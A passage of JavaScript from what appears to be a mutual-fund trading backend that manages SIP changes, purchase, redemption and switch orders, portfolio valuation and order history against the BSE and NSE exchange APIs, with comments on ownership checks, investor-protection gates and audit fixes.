  cancelXsp = async (req, res) =>
    this.withOwnedSip(req, res, async (sip, regNo, input) => {
      // Eligibility is BSE's word on the registration, not the browser's. A SIP already
      // cancelled or expired must not be sent again — BSE answers that with a code the
      // investor cannot act on.
      const status = String(sip.status || sip.sxp_status || "").toLowerCase();
      if (/cancel|close|expire|stop/.test(status)) {
        return res.status(409).json({ status: "error", message: "This SIP is already cancelled." });
      }
      // Roadmap 3.3 / QA B21 — a cancel the client's RM started, now authorised: spend it, once.
      if (input.approval_id) {
        const held = await checkApproval(req, { kind: "sip_cancel", scheme_code: regNo, amount: 0, approval_id: input.approval_id });
        if (held) return res.status(403).json(held);
      }
      return this.handleTrxnRequest(
        "cancelXsp",
        buildCancelXspPayload(regNo, { reason: input.reason, sxpType: StarMFController.sxpTypeOfRow(sip) }),
        res
      );
    });

  pauseXsp = async (req, res) =>
    this.withOwnedSip(req, res, (sip, regNo, input) =>
      this.handleTrxnRequest(
        "pauseXsp",
        buildPauseXspPayload(regNo, { installments: input.ninstallments, from: input.paused_from }),
        res
      )
    );

  resumeXsp = async (req, res) =>
    this.withOwnedSip(req, res, (sip, regNo, input) =>
      this.handleTrxnRequest("resumeXsp", buildResumeXspPayload(regNo, { reason: input.resume_reason }), res)
    );

  /** Ticket 19 — Top-Up, against the scheme's own published limits. */
  topupXsp = async (req, res) =>
    this.withOwnedSip(req, res, async (sip, regNo, input) => {
      const limits = await this.sipLimitsFor(sip.src_scheme || sip.scheme || input.scheme);
      const invalid = validateTopup(input, limits);
      if (invalid) return res.status(400).json({ status: "error", message: invalid });
      // Audit #32 — a top-up puts more money into the scheme, so it takes the same gates as
      // the registration it extends (disclaimers, suitability, consent trail). It skipped
      // them all, which made /topupXsp the one buy that needed no acknowledgement. Judged on
      // BSE's own row for this SIP, never on a scheme the browser names.
      const gate = await this.gateOrder(req, await this.lookupScheme(sip.src_scheme || sip.scheme));
      if (gate) return res.status(gate.httpStatus || 403).json(gate);
      return this.handleTrxnRequest(
        "topupXsp",
        buildTopupXspPayload(regNo, input, { email: req.investor?.email || "", refId: req.consentRef }),
        res
      );
    });

  /**
   * Ticket 21 — modify amount / date / frequency.
   *
   * BSE has no sxp_update, so this registers the replacement FIRST and cancels the original
   * only once that succeeded. The other order would mean a failed registration leaves the
   * investor with no SIP at all; this way the worst case is two SIPs, which is visible on
   * the SIPs page and reversible. "Existing SIP data must not be corrupted" picks the order.
   */
  modifyXsp = async (req, res) =>
    this.withOwnedSip(req, res, async (sip, regNo, input) => {
      const ucc = req.ucc || investorUcc(req.investor);
      const status = String(sip.status || sip.sxp_status || "").toLowerCase();
      if (/cancel|close|expire|stop/.test(status)) {
        return res.status(409).json({ status: "error", message: "This SIP is no longer active, so it cannot be modified." });
      }

      const intent = mergeSipChanges(sip, input);
      const limits = await this.sipLimitsFor(intent.scheme);
      const invalid = validateSip(intent, limits.minAmount != null ? { minSip: limits.minAmount } : {});
      if (invalid) return res.status(400).json({ status: "error", message: invalid });

      // A modification registers a fresh SIP, so it is a new purchase instruction and takes
      // the same gates. Skipping it here would make /modifyXsp the way around them.
      // Roadmap 3.3 / QA B21 — a modify the client's RM started names the approval it spends.
      const gate = await this.gateOrder(req, await this.lookupScheme(intent.scheme), {
        approval: input.approval_id
          ? { kind: "sip_modify", scheme_code: regNo, scheme_name: "", amount: Number(intent.amount) || 0, approval_id: input.approval_id }
          : null,
      });
      if (gate) return res.status(gate.httpStatus || 403).json(gate);

      const kyc = req.investor?.kyc || {};
      const registered = await this.callTrxn(
        "xspRegister",
        buildXspRegisterPayload(intent, {
          ucc,
          memberCode: this.memberCode,
          email: req.investor?.email || "",
          dpId: kyc.dp_id,
          clientId: kyc.client_id,
          refId: req.consentRef,
        })
      );
      if (registered?._status) {
        // Nothing has changed yet — the original SIP is untouched and still running. BSE's
        // own reason is kept, but the reassurance is appended rather than replaced by it:
        // "BSE said no" on its own leaves the investor wondering if they still have a SIP.
        const why = String(registered.message || "").trim();
        return res.status(registered._status).json({
          status: "error",
          message: `${why ? `${why}. ` : ""}Your existing SIP is unchanged.`,
        });
      }

      const cancelled = await this.callTrxn("cancelXsp", buildCancelXspPayload(regNo, { reason: "Modified by investor" }));
      if (cancelled?._status) {
        // The new SIP is live and the old one is not cancelled. Say so plainly rather than
        // reporting success — the investor would otherwise be debited twice without warning.
        return res.status(207).json({
          status: "partial",
          message:
            "Your new SIP is registered, but the original could not be cancelled. Cancel it from Manage SIPs so you are not debited twice.",
          data: { registered: registered?.data ?? null, old_reg_no: regNo },
        });
      }
      return res.json({
        status: "success",
        message: "SIP updated.",
        data: { registered: registered?.data ?? null, cancelled_reg_no: regNo },
      });
    });

  /**
   * The scheme's own SIP limits, from the same BSE master the fund page reads. Returns {}
   * when the scheme cannot be resolved — an unknown limit is not checked, rather than
   * replaced with a floor nobody published.
   */
  async sipLimitsFor(schemeCode) {
    const code = String(schemeCode || "").trim();
    if (!code) return {};
    try {
      // The index carries minSip (mapScheme reads it out of systematic[]) but deliberately
      // not the max or the multiple — the full frequency rulebook is 40MB+ across 11k
      // schemes, so it is only built on demand by /scheme-details. An unchecked max is the
      // right trade here: BSE still enforces it, the investor just hears about it later.
      const { list } = await getCatalogue(this, { scheme_code: code, length: 1 });
      const row = (list || [])[0];
      return row?.minSip != null ? { minAmount: Number(row.minSip) } : {};
    } catch (e) {
      console.warn("[xsp] scheme limits unavailable:", e.message);
      return {};
    }
  }

  // Order Methods
  purchaseNewOrder = async (req, res) => {
    if (!req.body || !Object.keys(req.body).length) {
      return res.status(400).json({ status: "error", message: "Order payload is required" });
    }
    const parsed = validateOrder(req.body);
    if (!parsed.ok) {
      return res.status(400).json({ status: "error", message: parsed.error });
    }
    // Audit #42 — a redemption pays money out, so it waits for a verified PAN. The browser's
    // KYC check was the only gate, and a direct call walked past it.
    if (String(parsed.order.type || "").toLowerCase() === "r" && !panVerified(req.investor)) {
      return res.status(403).json({ status: "error", code: "pan_not_verified", message: PAN_NOT_VERIFIED });
    }
    // Admin ne scheme chhupayi ho to nayi purchase nahi — list se hatana kaafi nahi,
    // purana buy link kaam karta rehta. Redemption par ye guard nahi lagta: chhupi hui
    // scheme mein pade units nikalne se kabhi nahi roka jata.
    // Audit #46 — a switch BUYS its destination, so a hidden destination is refused too.
    const buying = String(parsed.order.type || "").toLowerCase();
    if (buying === "p" || buying === "sw") {
      const hidden = await getHidden();
      if (isHidden(hidden, { scheme_bse_code: buying === "sw" ? parsed.order.dest_scheme : parsed.order.scheme })) {
        return res.status(403).json({
          status: "error",
          message: "This scheme is not available for investment.",
        });
      }
    }
    const ucc = req.ucc || investorUcc(req.investor);
    const scheme = await this.lookupScheme(parsed.order.scheme);
    // Owner 2026-12-09 — an NFO listed only on NSE has no BSE code: the browser sends its ISIN
    // and it is bought straight on NSE. BSE never sees it, so it cannot be placed twice. A
    // purchase only, only while NSE's own master says the offer is open today.
    const nseNfo = !scheme && buying === "p" && nseConfigured()
      ? await nse.openNfo(parsed.order.scheme).catch((e) => (console.warn("[nse] nfo lookup failed:", e.message), null))
      : null;
    // QA 13.7 — the admin's Min Lumpsum, on top of the scheme's own. Only a purchase has a
    // house floor; a redemption is the investor's exit and takes the scheme's minimum alone.
    const houseFloor = String(parsed.order.type || "").toLowerCase() === "p"
      ? (await getLimits()).minLumpsum
      : 0;
    const nfoMin = nseNfo ? Math.max(Number(nseNfo.min_investment) || 0, houseFloor) : 0;
    const limits = !nseNfo
      ? checkSchemeLimits(parsed.order, scheme, houseFloor)
      : Number(parsed.order.amount) < nfoMin ? { ok: false, error: `Minimum investment is ₹${nfoMin}` } : { ok: true };
    if (!limits.ok) {
      return res.status(400).json({ status: "error", message: limits.error });
    }
    // Tickets 22 and 24, on anything that BUYS. A one-off redemption is deliberately exempt
    // from BOTH gates: it is the investor's exit, and it has to work on the worst day. The
    // suitability gate would trap them in a fund their profile no longer permits, and the
    // disclaimer gate fails closed — if /disclaimers is unreachable nothing can be ticked,
    // so gating the sell would mean an outage locks up their money. A SWP is gated instead
    // (see xspRegister): it is a schedule set up in advance, never an emergency exit, and a
    // one-off redemption is still there when it cannot be registered.
    //
    // A switch counts. It buys into dest_scheme, so that is the scheme to judge — judging
    // the source, which is being sold, would make type:"sw" the way around the whole gate.
    const orderType = String(parsed.order.type || "").toLowerCase();
    if (orderType === "p" || orderType === "sw") {
      const target = orderType === "sw" ? await this.lookupScheme(parsed.order.dest_scheme) : scheme;
      // Audit #46 — same fund house, switch allowed out of the source and into the
      // destination, destination open for investment. All of it used to be left to BSE.
      if (orderType === "sw") {
        const refusal = switchRefusal(scheme, target);
        if (refusal) return res.status(400).json({ status: "error", code: "switch_not_allowed", message: refusal });
      }
      // SRS §4 — the amount that would leave the investor's bank is what a threshold is
      // about, so it is judged on the order's own amount, against the scheme being bought.
      const gate = await this.gateOrder(req, target, {
        approval: {
          kind: orderType === "sw" ? "switch" : "purchase",
          scheme_code: String(orderType === "sw" ? parsed.order.dest_scheme : parsed.order.scheme || ""),
          // `name` is what mapScheme returns; `scheme_name` was never set (see xspRegister).
          scheme_name: nseNfo?.scheme_name || mapScheme(target || {})?.name || "",
          amount: Number(parsed.order.amount) || 0,
          // Audit #49 — what to place again from Orders once an admin approves it.
          intent:
            orderType === "sw"
              ? {
                  scheme: String(parsed.order.scheme),
                  dest_scheme: String(parsed.order.dest_scheme),
                  folio: String(parsed.order.folio || ""),
                  amount: Number(parsed.order.amount) || 0,
                  all_units: Boolean(parsed.order.all_units),
                }
              : { scheme: String(parsed.order.scheme), amount: Number(parsed.order.amount) || 0 },
          approval_id: req.body?.data?.approval_id,
        },
      });
      if (gate) return res.status(gate.httpStatus || 403).json(gate);
    }
    // QA 3.8 — the same lock-in the browser refuses, refused where a direct API call cannot
    // walk around it. A switch counts: it SELLS the source folio, so the source is what is
    // locked. Fails open in every uncertain case (see mf/lockin.js) — BSE performs the
    // authoritative check, and this must never be the thing that traps an investor's money.
    if (orderType === "r" || orderType === "sw") {
      // Wrapped whole: this guard reads two upstreams (the enrichment feed and order_list),
      // and a redemption must survive both being down. Only a positive verdict may refuse —
      // a THROW here must never be the reason someone cannot reach their own money.
      let verdict = null;
      try {
        // The SAME effective lock-in /scheme-details serves the browser: BSE's own column
        // wins, but it is empty on this host, so an ELSS (locked three years by law) is only
        // visible through the enrichment feed's years. Reading mapScheme alone would make
        // this guard dead code on every scheme we actually have data for.
        const mapped = mapScheme(scheme || {});
        const extra = (await getEnrichment(mapped?.scheme_bse_code || parsed.order.scheme)) || {};
        const lockIn = mapped?.lockIn || lockInFromYears(extra.lockInYears);
        if (lockIn) {
          // null = the list could not be read, which is "unknown", not "empty folio".
          const rows = await this.heldRows(ucc, parsed.order.scheme, parsed.order.folio);
          if (rows) {
            verdict = redemptionVerdict({ lockIn, rows, allUnits: Boolean(parsed.order.all_units) });
          }
        }
      } catch (e) {
        console.warn("[lockin] guard skipped:", e.message);
      }
      if (verdict?.block) {
        return res.status(403).json({ status: "error", message: verdict.reason });
      }
    }
    // Roadmap 3.3 / QA A9 — a redemption an RM started for this client, now authorised by the
    // client's 2FA. It takes the gate a SWP takes (disclaimers, and the consent trail with the
    // RM's EUIN) and spends the named approval here, so it is placed once. The investor's own
    // redemption names no approval and still skips the gate, as above.
    const redeemApproval = orderType === "r" ? req.body?.data?.approval_id : null;
    if (redeemApproval) {
      const gate = await this.gateOrder(req, null, {
        suitability: false,
        orderType: "redeem",
        approval: { kind: "redeem", scheme_code: String(parsed.order.scheme || ""), scheme_name: "", amount: Number(parsed.order.amount) || 0, approval_id: redeemApproval },
      });
      if (gate) return res.status(gate.httpStatus || 403).json(gate);
    }
    const mobile = normalizeMobile(parsed.order.mobnum) || investorMobile(req.investor);
    if (!mobile) return res.status(400).json({ status: "error", message: "A valid investor mobile number is required." });
    const dp = parsed.order.depository_acct?.dp_id ? parsed.order.depository_acct : await this.lookupDepository(ucc);
    // ponytail: payload wahi jo order 5001433387 par chala tha — scheme code jaisa
    // frontend bheje, mode DP par, aur koi pre-flight guard nahi. Resolved code aur
    // allowedModes ne isay tor diya tha; BSE ko khud faisla karne do.
    const normalized = normalizeOrder(
      { ...parsed.order, ...(req.consentRef ? { mem_ord_ref_id: req.consentRef } : {}), depository_acct: dp || {} },
      // Audit #33 — set only by gateOrder, from the register-checked RM declaration; a
      // redemption never passes the gate, so it stays execution-only as before.
      { ucc, memberCode: this.memberCode, mobile, euin: req.rmEuin || "" }
    );
    if (nseNfo) {
      try {
        return res.json(await nse.placeOrder(normalized, { isin: nseNfo.scheme_isin, ucc, euin: req.rmEuin || "" }));
      } catch (e) {
        console.error("[nse] nfo order failed:", e.message);
        return res.status(502).json({ status: "error", exchange: "NSE", message: `NSE did not accept the order: ${e.message}` });
      }
    }
    const reqObj = { data: { orders: [normalized] } };
    // QA B3 — BSE down: the same purchase/redemption goes to NSE under the same UCC. A switch
    // stays BSE-only (NSE's SWITCH API is separate and not wired).
    const isin = mapScheme(scheme || {})?.scheme_isin;
    const fallback = nseConfigured() && isin && (orderType === "p" || orderType === "r")
      ? () => nse.placeOrder(normalized, { isin, ucc, euin: req.rmEuin || "" })
      : null;
    return this.handleTrxnRequest("purchaseNewOrder", reqObj, res, undefined, { fallback });
  };
  updatePurchaseOrder = async (req, res) => {
    if (!req.body || !Object.keys(req.body).length) {
      return res.status(400).json({ status: "error", message: "Order payload is required" });
    }
    return this.handleTrxnRequest("updatePurchaseOrder", bindUcc(req.body, req.ucc, this.memberCode), res);
  };
  getOrder = async (req, res) => {
    if (!req.body || !Object.keys(req.body).length) {
      return res.status(400).json({ status: "error", message: "Order id is required" });
    }
    // An order id on its own names ANY order on the member's book, and the UCC check never
    // looks at an id — so this answered for other investors' orders too. Only the caller's own.
    if (!(await this.ownsOrder(req, req.body?.data?.id ?? req.body?.data?.order_id))) {
      return res.status(404).json({ status: "error", message: "Order not found" });
    }
    return this.handleTrxnRequest("getOrder", req.body, res);
  };

  /** True when `id` is one of the caller's orders: placed through the app, or in their QA book. */
  async ownsOrder(req, id) {
    if (id == null || id === "") return false;
    const want = String(id);
    const canned = qaAnswer("getAllOrders", { data: { filter_param: { ucc: [req.ucc] } } });
    if (canned?.data?.lists?.some((o) => String(o.id) === want)) return true;
    return (await storedOrders(req)).some((o) => String(o.id) === want);
  }

  /**
   * Units this UCC actually holds in a scheme, optionally narrowed to one folio.
   *
   * Ticket 18's "available units/balance must be validated" — against BSE, not against
   * whatever the page believes. Returns null when the holdings cannot be read, which is
   * "unknown" and lets the order through to BSE's own check; returning 0 there would
   * reject a real holding because a list call timed out.
   */
  async unitsHeld(ucc, schemeCode, folio) {
    const mine = await this.heldRows(ucc, schemeCode, folio);
    if (mine === null) return null;
    // No matching row is a real answer — nothing is held here — unlike an unreadable list.
    // Audit #18 — net of what was sold. Adding every row counted a redemption's units as
    // still held (QA1000002 read 523.867 units for the 366.697 the portfolio shows).
    return Math.max(0, Math.round(netUnits(mine) * 1000) / 1000);
  }

  /**
   * Audit #18 — what a folio is worth today: units held × the AMFI NAV the portfolio values it
   * at, behind the same plausibility check (a neighbouring plan's NAV must not refuse anything).
   * null whenever a part is unknown — a missing price is never a reason to stop a withdrawal.
   */
  async folioValue(ucc, schemeCode, folio, units) {
    if (!(Number(units) > 0)) return null;
    const rows = await this.heldRows(ucc, schemeCode, folio);
    if (!rows?.length) return null;
    const isin = rows.map((o) => o.scheme_isin).find(Boolean) || "";
    const invested = netUnits(rows, "amount");
    const { navs } = (await getNavs(this).catch(() => null)) || {};
    const nav = navs ? navFor(navs, isin, schemeCode) : null;
    if (!navLooksPlausible(invested, units, nav)) return null;
    return Math.round(Number(units) * nav * 100) / 100;
  }

  /**
   * The order_list rows for one scheme + folio that represent units actually held.
   *
   * Split out of unitsHeld so the lock-in guard measures the SAME rows the balance check
   * does — two independent readings of "what is in this folio" is how the two would drift
   * apart. Returns null when the list cannot be read, which every caller must treat as
   * "unknown" rather than as an empty folio.
   */
  async heldRows(ucc, schemeCode, folio) {
    const want = String(schemeCode || "").trim().toUpperCase();
    if (!ucc || !want) return null;
    const result = await this.callTrxn("getAllOrders", {
      data: {
        fields: ["ALL"],
        start: 0,
        length: 100,
        filter_param: { ucc: [ucc], member_code: this.memberCode, open_close: "o" },
      },
    });
    if (result?._status) return null;
    const HELD = new Set(["ALLOTTED", "ACCEPTED", "PAID"]);
    const rows = result?.data?.lists || result?.data?.items || result?.items || [];
    const wantFolio = String(folio || "").trim();
    return rows.filter((o) => {
      if (o?.status && !HELD.has(String(o.status).toUpperCase())) return false;
      const code = String(o?.scheme || o?.scheme_code || o?.scheme_bse_code || "").trim().toUpperCase();
      if (code !== want) return false;
      if (!wantFolio) return true;
      return String(o?.folio_num || o?.folio || "").trim() === wantFolio;
    });
  }

  getClientPortfolio = async (req, res) => {
    try {
      // The caller's own UCC only. A body-supplied one was the fallback for an investor with
      // none of their own — which let any logged-in user read another investor's book.
      const ucc = req.ucc || investorUcc(req.investor);
      if (!ucc) {
        return res.status(400).json({ status: "error", message: "ucc is required" });
      }
      const reqObj = {
        data: {
          fields: ["ALL"],
          start: 0,
          length: 100,
          // ponytail: sirf yehi shape BSE accept karta hai — member_code filter_param ke
          // andar string, aur open_close lowercase "o". Data level par member_code (string
          // ya object) "required" deta hai, array/object filter mein "invalid_json".
          // status filter yahan mat bhejo, wo unproven hai — neeche JS mein filter karte hain.
          filter_param: { ucc: [ucc], member_code: this.memberCode, open_close: "o" },
        },
      };
      const result = await new Promise((resolve, reject) => {
        this.handleTrxnRequest("getAllOrders", reqObj, {
          json: (data) => resolve(data),
          status: (code) => ({ json: (data) => resolve({ ...data, _status: code }) }),
        });
      });
      // ponytail: order_list `data.lists` deta hai, `items` nahi — success response se
      // confirmed. Purane keys fallback ke taur par rakhe hain.
      const HELD = new Set(["ALLOTTED", "ACCEPTED", "PAID"]);
      const rows = result?.data?.lists ?? result?.data?.items ?? result?.items;
      if (result?._status >= 400 || result?.status === false || ["error", "failed", "failure"].includes(String(result?.status).toLowerCase()) || !Array.isArray(rows)) {
        return res.status(502).json({ status: "error", message: "Holdings from the exchange are unavailable. The last reported snapshot has not been cleared." });
      }
      const items = rows.filter((o) => !o?.status || HELD.has(String(o.status).toUpperCase()));
      // order_list names the scheme but never its category, so every row used to fall back
      // to the literal "Mutual Fund" and the portfolio allocation pie drew one slice —
      // technically true, useless as a chart. The master index already holds the real
      // category for all 11k schemes; look it up by whichever identifier the row carries.
      const catIndex = schemeCategories();
      const categoryOfRow = (o) =>
        catIndex[String(o.scheme || "").trim().toUpperCase()] ||
        catIndex[String(o.scheme_isin || "").trim().toUpperCase()] ||
        o.scheme_category ||
        "Mutual Fund";
      // A holding is a POSITION, not an order. order_list hands back one row per
      // transaction, and mapping those straight through meant three purchases into one
      // folio showed as three identical lines in the portfolio and three identical
      // entries in the Redeem and Switch dropdowns — with a third of the money on each.
      // Fold them onto scheme + folio, which is what a folio IS.
      //
      // Redemptions and switch-outs have to come back OFF the position; adding their
      // amount would report more invested after selling than before.
      const OUT = /^(r|redeem|redemption|sw[\s_-]*out|switch[\s_-]*out|stp[\s_-]*out|swp)$/i;
      const signOf = (o) => (OUT.test(String(o.trxn_type || o.order_type || "").trim()) ? -1 : 1);

      const byFolio = new Map();
      for (const o of items) {
        const code = String(o.scheme || "").trim();
        const folio = o.folio_num || o.folio || "";
        const key = `${code.toUpperCase()}|${folio}`;
        const sign = signOf(o);
        const existing = byFolio.get(key);
        if (!existing) {
          byFolio.set(key, {
            // ponytail: BSE ke apne key naam — order_list `src_scheme_name` aur `folio_num`
            // deta hai. Purane naam pehle padhe ja rahe the, is liye folio hamesha khali
            // milta tha aur redeem "Folio is missing" par ruk jata.
            scheme_name: o.src_scheme_name || o.scheme_name || o.scheme,
            scheme_bse_code: o.scheme,
            scheme_isin: o.scheme_isin || "",
            inv_amo: sign * Number(o.amount || 0),
            folio,
            units: sign * Number(o.units || 0),
            // Latest NAV wins; an average of NAVs across dates is not a price of anything.
            nav: Number(o.nav || 0),
            status: o.status,
            ret_percentage: 0,
            scheme_category: categoryOfRow(o),
            orders: 1,
          });
          continue;
        }
        existing.inv_amo += sign * Number(o.amount || 0);
        existing.units += sign * Number(o.units || 0);
        existing.orders += 1;
        if (Number(o.nav) > 0) existing.nav = Number(o.nav);
      }

      // Today's price, so a holding can be valued at all.
      //
      // `ret_percentage` used to be the literal 0 on every row. Everything downstream reads
      // it: the dashboard's Returns tile, the sort-by-returns control, and — through
      // `currentValue = invested + returns` — the input to XIRR. So the portfolio reported a
      // flat 0% return and a ~0% p.a. rate with total confidence, on any account.
      //
      // The `nav` on an order_list row is the ALLOTMENT nav, the price that was paid; it
      // cannot value anything today. This is the same AMFI store the fund pages price from.
      // A scheme it does not know stays null rather than 0 — "not known" and "no gain" are
      // different answers and only one of them is honest.
      // `{ navs }` — getNavs returns the wrapper { at, loaded, date, navs } and every lookup
      // helper wants the flat map inside it. Passing the wrapper looks fine and silently
      // resolves nothing, which is how this shipped once already.
      const { navs } = (await getNavs(this).catch(() => null)) || {};

      const holdings = Array.from(byFolio.values())
        // A folio sold down to nothing is not a holding. Keeping it would offer the
        // investor a Redeem button for units they no longer have.
        .filter((h) => h.inv_amo > 0 || h.units > 0)
        .map((h) => {
          const inv = Math.round(h.inv_amo * 100) / 100;
          const units = Math.round(h.units * 1000) / 1000;
          const today = navs ? navFor(navs, h.scheme_isin, h.scheme_bse_code) : null;

          // A NAV far from what was actually paid per unit belongs to a different plan under
          // a neighbouring ISIN, not to this holding. Refuse to value rather than publish it.
          const plausible = navLooksPlausible(inv, units, today);
          const value = plausible && units > 0 ? units * today : null;
          return {
            ...h,
            inv_amo: inv,
            units,
            // Only report the price we were willing to value at, so the UI never shows a
            // NAV next to a blank valuation and invites someone to do the sum themselves.
            current_nav: plausible ? today : null,
            current_value: value == null ? null : Math.round(value * 100) / 100,
            ret_percentage:
              value == null || inv <= 0 ? null : Math.round(((value - inv) / inv) * 10000) / 100,
          };
        });
      // ponytail: unpaid orders holding nahi hain, magar UI ko farq batana hai —
      // "kuch invest hi nahi kiya" aur "payment adhoori hai" ek jaisa nahi dikhna chahiye.
      const pending = rows.length - items.length;
      return res.json({ status: "success", data: { holdings, count: holdings.length, pending } });
    } catch (error) {
      return res.status(500).json({ status: "error", message: error.message });
    }
  };

  /**
   * Every order this UCC has ever placed — the investor-facing transaction history.
   *
   * getClientPortfolio asks the same BSE endpoint but keeps only open, allotted orders,
   * because it is building a holdings list. History is the opposite: a rejected purchase
   * and a completed redemption are exactly what the investor came to look at.
   *
   * BSE's order_list needs `open_close`, and its own sample only ever sends "o" — whether
   * it can be omitted is unproven, so this asks for each side separately with the payload
   * shape that is known to work and merges the two. If the closed leg fails, the open one
   * still answers and the page shows what it can rather than erroring out.
   */
  /**
   * Every order BSE holds for this UCC, open and closed legs merged, in one shape. Shared by
   * the investor's order history and the scheduled poll (roadmap 3.1).
   */
  async bseOrderList(ucc) {
    const fetchSide = async (openClose) => {
      const reqObj = {
        data: {
          fields: ["ALL"],
          start: 0,
          length: 100,
          filter_param: { ucc: [ucc], member_code: this.memberCode, open_close: openClose },
        },
      };
      const result = await new Promise((resolve) => {
        this.handleTrxnRequest("getAllOrders", reqObj, {
          json: (data) => resolve(data),
          status: (code) => ({ json: (data) => resolve({ ...data, _status: code }) }),
        });
      });
      if (result?._status) {
        console.warn("[orders] BSE order_list failed", { ucc, open_close: openClose, status: result._status });
        return [];
      }
      return result?.data?.lists || result?.data?.items || result?.items || [];
    };

    const [open, closed] = await Promise.all([fetchSide("o"), fetchSide("c")]);

    // The same order can surface on both legs while it is settling; the id is BSE's,
    // so dedupe on it and fall back to a composite key when a row carries none.
    const seen = new Set();
    const merged = [...open, ...closed].filter((o) => {
      const key = String(o?.id ?? o?.order_id ?? `${o?.scheme}|${o?.order_date}|${o?.amount}`);
      if (seen.has(key)) return false;
      seen.add(key);
      return true;
    });

    // BSE spells the same field several ways across endpoints, so read every alias the
    // rest of this controller already knows about rather than guessing one.
    return merged.map((o) => ({
      id: o.id ?? o.order_id ?? null,
      date: o.order_date || o.trxn_date || o.created_at || null,
      scheme_name: o.src_scheme_name || o.scheme_name || o.scheme || "",
      scheme_bse_code: o.scheme || o.scheme_code || "",
      type: o.trxn_type || o.order_type || o.transaction_type || "",
      amount: Number(o.amount || 0),
      units: Number(o.units || 0),
      nav: Number(o.nav || 0),
      folio: o.folio_num || o.folio || "",
      isin: o.scheme_isin || o.isin || "",
      status: o.status || "",
      remarks: o.remarks || o.message || "",
    }));
  }

  /**
   * Roadmap 3.1 / QA B2 — Laravel's scheduled poll (orders:poll). For each UCC it sends the
   * orders it still holds as unsettled; we read BSE's list for that UCC and answer with the
   * updates Laravel should record, computed exactly as orderHistory computes them.
   * ponytail: one UCC at a time, so a batch of 50 is at most 100 order_list calls in sequence.
   */
  pollOrderStatus = async (req, res) => {
    const items = req.body?.items;
    if (!Array.isArray(items) || items.length > 50) {
      return res.status(422).json({ status: "error", message: "items must be an array of at most 50 UCCs." });
    }
    const updates = [];
    for (const item of items) {
      const ucc = String(item?.ucc || "").trim();
      const stored = Array.isArray(item?.orders) ? item.orders : [];
      if (!ucc || !stored.length) continue;
      const changes = statusChanges(stored, await this.bseOrderList(ucc));
      if (changes.length) updates.push({ ucc, updates: changes });
    }
    return res.json({ status: "success", data: { updates } });
  };

  orderHistory = async (req, res) => {
    try {
      // The caller's own UCC only. A body-supplied one was the fallback for an investor with
      // none of their own — which let any logged-in user read another investor's book.
      const ucc = req.ucc || investorUcc(req.investor);
      if (!ucc) {
        return res.status(400).json({ status: "error", message: "ucc is required" });
      }

      const orders = await this.bseOrderList(ucc);

      // QA 3.4 — "nothing gets updated in /user/mutual_fund/orders, only in /user/order".
      //
      // This read BSE's order_list and nothing else. An order placed through the app is
      // written to Laravel's `bse_orders` the moment it is accepted, but BSE's own list can
      // take a settlement cycle to show it — and on a demo UCC it may never. /user/order
      // reads Laravel directly, so the same order appeared there and not here. Two pages,
      // one query key, two different answers.
      //
      // Merged here rather than in either page: both already call this endpoint, so the
      // fix lands once instead of twice, and every future caller inherits it.
      const stored = await storedOrders(req);
      // Audit #48 — status sync without a cron. BSE has just said where each order stands, so
      // any stored order it has settled (allotted / rejected / cancelled) is reported to
      // Laravel, which records it and tells the investor once per change. Not awaited: a page
      // load must not wait on an email being sent.
      reportStatusChanges(req, statusChanges(stored, orders)).catch(() => {});
      const known = new Set(orders.map((o) => orderKey(o)));
      const storedById = new Map(stored.filter((r) => r.id != null).map((r) => [String(r.id), r]));
      for (const o of orders) {
        // A row BSE names only by its scheme code takes the name the investor saw when it
        // was placed, which Laravel kept (Audit #11: a basket leg read as a bare code).
        const mine = storedById.get(String(o.id));
        if (mine?.scheme_name && (!o.scheme_name || o.scheme_name === o.scheme_bse_code)) o.scheme_name = mine.scheme_name;
      }
      for (const row of stored) {
        if (!known.has(orderKey(row))) orders.push(row);
      }

      // Newest first. Rows with no date sink to the bottom rather than jumbling the top.
      orders.sort((a, b) => (Date.parse(b.date) || 0) - (Date.parse(a.date) || 0));

      // QA I52 — the Orders page asks for one filtered page; every other caller (holdings,
      // XIRR, reports) sends no `length` and still gets the whole list.
      if (req.body?.length != null) return res.json({ status: "success", data: pageOrders(orders, req.body) });

      return res.json({ status: "success", data: { orders, count: orders.length } });
    } catch (error) {
      return res.status(500).json({ status: "error", message: error.message });
    }
  };

  /**
   * Audit #49 — cancel a lumpsum purchase BSE has not settled yet.
   *
   * Was: the body forwarded to BSE with only the UCC rebound, so any order id on the member's
   * book could be named, and nothing said whether it was a purchase or already allotted. Now:
   * the caller's own order (Laravel's record or their QA book), a purchase, not final — then
   * BSE decides, in the template's shape. A cancel BSE accepts is recorded as Cancelled.
   */
  cancelPurchaseOrder = async (req, res) => {
    const input = req.body?.data || req.body || {};
    const id = String(input.id ?? input.order_id ?? "").trim();
    if (!id) return res.status(400).json({ status: "error", message: "Order id is required" });

    const canned = qaAnswer("getAllOrders", { data: { filter_param: { ucc: [req.ucc] } } })?.data?.lists?.find(
      (o) => String(o.id) === id
    );
    const stored = canned ? null : (await storedOrders(req)).find((o) => String(o.id) === id);
    const mine = canned || stored;
    if (!mine) return res.status(404).json({ status: "error", message: "Order not found" });

    const type = String(canned ? canned.trxn_type : stored.type);
    if (!/^(p|purchase)$/i.test(type)) {
      return res.status(409).json({ status: "error", message: "Only a lumpsum purchase can be cancelled here." });
    }
    if (/ALLOT|COMPLET|REJECT|CANCEL|FAIL/i.test(String(mine.status))) {
      return res.status(409).json({ status: "error", message: `This order is already ${String(mine.status).toLowerCase()}.` });
    }

    if (stored?.terminal === "NSE") {
      try {
        await nse.cancelOrder({ ucc: req.ucc, orderId: id, remarks: input.remark || "Cancelled by investor" });
      } catch (e) {
        return res.status(502).json({ status: "error", exchange: "NSE", message: e.message });
      }
      await reportStatusChanges(req, [
        { bse_order_id: Number(id), state: "cancelled", bse_status: "CANCELLED", remarks: "Cancelled by investor" },
      ]);
      return res.json({ status: "success", message: "Order cancelled.", data: null });
    }
    // pan_holders / holding_nature come from BSE's own UCC record; a QA book has none.
    const info = canned ? null : await this.lookupUcc(req.ucc);
    const result = await this.callTrxn("cancelPurchaseOrder", buildCancelOrderPayload(id, { ucc: req.ucc, info, remark: input.remark }));
    const failure = result?._status ? String(result.message || "The exchange did not cancel the order.") : bseFailure(result);
    if (failure) return res.status(502).json({ status: "error", message: failure });

    await reportStatusChanges(req, [
      { bse_order_id: Number(id), state: "cancelled", bse_status: "CANCELLED", remarks: "Cancelled by investor" },
    ]);
    return res.json({ status: "success", message: "Order cancelled.", data: result?.data ?? null });
  };
  listPaymentDetail = async (req, res) => {
